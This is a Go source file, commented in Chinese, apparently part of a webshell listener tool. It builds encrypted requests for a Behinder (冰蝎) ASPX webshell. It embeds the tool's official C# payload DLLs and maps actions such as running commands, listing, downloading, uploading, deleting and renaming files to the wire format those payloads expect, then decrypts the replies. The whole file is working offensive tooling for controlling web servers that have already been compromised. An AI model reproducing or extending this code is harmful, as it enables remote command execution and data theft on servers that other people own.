package payload

// ASPX 后端复用**冰蝎官方**的 C# 载荷（Cmd / BasicInfo / FileOperation / Echo.dll）。
//
// 为什么不自写：ASPX 马要求请求体是「解密后能被 Assembly.Load 的托管程序集」，
// 自写就得在构建机上有 C# 编译器；官方 DLL 已经把这套活干完了，且它们自己
// 就用 `~~~~~~` 尾标从请求体里取参数（冰蝎 v4 的约定），所以这里照着它的
// 线格式拼即可：
//
//	请求体 = 程序集字节 + "~~~~~~" + name:base64(value),name2:base64(value2)…
//	响应体 = AES-128-CBC(IV=密钥) 的 JSON，JSON 每个值再 base64 一层
//
// 官方载荷读参数的方式是 `Request.InputStream.Seek(0)` 再找尾标——IIS 下
// BinaryRead 之后流仍可回退，所以大块文件也能走这条路（不需要挤请求头）。

import (
	_ "embed"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"sort"
	"strings"

	"xuantong/webshelllistener/engines/behinder/codec"
)

const aspxMark = "~~~~~~"

var (
	//go:embed assets/aspx/Cmd.dll
	aspxCmdDLL []byte
	//go:embed assets/aspx/BasicInfo.dll
	aspxBasicDLL []byte
	//go:embed assets/aspx/FileOperation.dll
	aspxFileDLL []byte
	//go:embed assets/aspx/Echo.dll
	aspxEchoDLL []byte
)

// ASPXAction 是 ASPX 后端的一次调用（官方载荷按「哪个 DLL + 哪些参数」区分动作）。
type ASPXAction struct {
	DLL    []byte
	Params Params
	// Raw 表示响应是裸字节（官方 download 模式直接回文件内容，不加密）。
	Raw bool
}

// ASPXSessionID 是官方 aspx 载荷要求的会话标识（16 位随机字母）。
const ASPXSessionID = "bhsession0000001"

// BuildASPX 组装 ASPX 请求。
func BuildASPX(c *codec.Codec, a ASPXAction) (*Request, error) {
	var b strings.Builder
	first := true
	keys := make([]string, 0, len(a.Params))
	for k := range a.Params {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		if !first {
			b.WriteByte(',')
		}
		first = false
		b.WriteString(k)
		b.WriteByte(':')
		b.WriteString(base64.StdEncoding.EncodeToString(a.Params[k]))
	}
	params := b.String()

	plain := make([]byte, 0, len(a.DLL)+len(aspxMark)+len(params))
	plain = append(plain, a.DLL...)
	plain = append(plain, aspxMark...)
	plain = append(plain, params...)

	body, err := c.Encode(plain)
	if err != nil {
		return nil, err
	}
	return &Request{Body: body}, nil
}

// PickASPX 把统一的 act 翻译成「哪个官方 DLL + 什么参数」。
//
// blockSize 是分片大小：官方 update/downloadPart 是按 blockIndex*blockSize
// 定位的，调用方必须保证 offset 对齐。
func PickASPX(p Params, blockSize int64) (ASPXAction, error) {
	act := string(p["act"])
	path := string(p["path"])
	switch act {
	case "cmd":
		return ASPXAction{DLL: aspxCmdDLL, Params: Params{
			"cmd": p["cmd"], "path": []byte(""), "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "info":
		return ASPXAction{DLL: aspxBasicDLL, Params: Params{
			"whatever": []byte(""), "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "ls":
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode": []byte("list"), "path": p["path"], "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "read":
		off := atoi(p["off"])
		if off == 0 && atoi(p["n"]) == 0 {
			// 整文件：官方 download 模式裸回内容
			return ASPXAction{DLL: aspxFileDLL, Raw: true, Params: Params{
				"mode": []byte("download"), "path": p["path"], "sessionId": []byte(ASPXSessionID),
			}}, nil
		}
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode":       []byte("downloadPart"),
			"path":       p["path"],
			"blockIndex": []byte(fmt.Sprintf("%d", off/blockSize)),
			"blockSize":  []byte(fmt.Sprintf("%d", blockSize)),
			"sessionId":  []byte(ASPXSessionID),
		}}, nil

	case "write":
		off := atoi(p["off"])
		// 官方载荷的 chunked upload 就是「首块 create + 后续 append」；
		// update 模式（按 blockIndex*blockSize 定位）在本机 IIS 上会因为
		// 上一请求的文件句柄未释放而报「正由另一进程使用」，所以这里跟着
		// 官方走 append 路线（写入是顺序推进的，偏移由调用方保证）。
		mode := "append"
		if off == 0 {
			mode = "create"
		}
		// 官方载荷的 content 参数本身是 base64 文本（客户端写的是
		// base64(文件块)），而尾标这一层又会 base64 一次——所以这里要把
		// 文件块先编成 base64 文本，再交给尾标层编一次。
		content := base64.StdEncoding.EncodeToString(p["data"])
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode":       []byte(mode),
			"path":       p["path"],
			"content":    []byte(content),
			"blockIndex": []byte(fmt.Sprintf("%d", off/blockSize)),
			"blockSize":  []byte(fmt.Sprintf("%d", blockSize)),
			"sessionId":  []byte(ASPXSessionID),
		}}, nil

	case "rm":
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode": []byte("delete"), "path": p["path"], "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "mkdir":
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode": []byte("createDirectory"), "path": p["path"], "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "mv":
		return ASPXAction{DLL: aspxFileDLL, Params: Params{
			"mode": []byte("rename"), "path": p["path"], "newPath": p["to"], "sessionId": []byte(ASPXSessionID),
		}}, nil

	case "size":
		// 官方载荷没有 size 模式：列出父目录再挑同名项（与客户端行为一致）
		return ASPXAction{}, fmt.Errorf("aspx: size 由引擎用 list 结果换算，不应直接下发")
	}
	return ASPXAction{}, fmt.Errorf("aspx 不支持的动作: %s（path=%s）", act, path)
}

// ParseOfficial 解开官方载荷的响应：AES-CBC → JSON → 每个值 base64 一层。
func ParseOfficial(text []byte) (map[string]string, error) {
	var raw map[string]string
	if err := json.Unmarshal(text, &raw); err != nil {
		return nil, fmt.Errorf("响应不是预期 JSON（前 200 字节: %s）", snippet(text))
	}
	out := make(map[string]string, len(raw))
	for k, v := range raw {
		dec, derr := base64.StdEncoding.DecodeString(v)
		if derr != nil {
			out[k] = v
			continue
		}
		out[k] = string(dec)
	}
	return out, nil
}

func atoi(b []byte) int64 {
	var v int64
	for _, c := range b {
		if c < '0' || c > '9' {
			if c == '-' {
				continue
			}
			break
		}
		v = v*10 + int64(c-'0')
	}
	return v
}

// ParseOfficialList 解析官方 FileOperation(mode=list) 的 msg：
// 一个 JSON 数组，元素形如 {name,size,lastModified,perm,type}，值再 base64 一层。
func ParseOfficialList(text []byte) ([]Entry, error) {
	var rows []map[string]string
	if err := json.Unmarshal(text, &rows); err != nil {
		return nil, fmt.Errorf("文件列表不是预期 JSON（前 200 字节: %s）", snippet(text))
	}
	out := make([]Entry, 0, len(rows))
	for _, r := range rows {
		e := Entry{
			Name: dec(r["name"]),
			Time: dec(r["lastModified"]),
			Perm: dec(r["perm"]),
		}
		if v := strings.TrimSpace(dec(r["size"])); v != "" {
			fmt.Sscanf(v, "%d", &e.Size)
		}
		e.IsDir = strings.EqualFold(dec(r["type"]), "directory") || strings.EqualFold(dec(r["type"]), "dir")
		out = append(out, e)
	}
	return out, nil
}

// DecodeDouble 处理官方 downloadPart 的 msg（base64 里面还有一层 base64）。
func DecodeDouble(s string) []byte {
	if b, err := base64.StdEncoding.DecodeString(strings.TrimSpace(s)); err == nil {
		return b
	}
	return []byte(s)
}

func dec(v string) string {
	if b, err := base64.StdEncoding.DecodeString(v); err == nil {
		return string(b)
	}
	return v
}
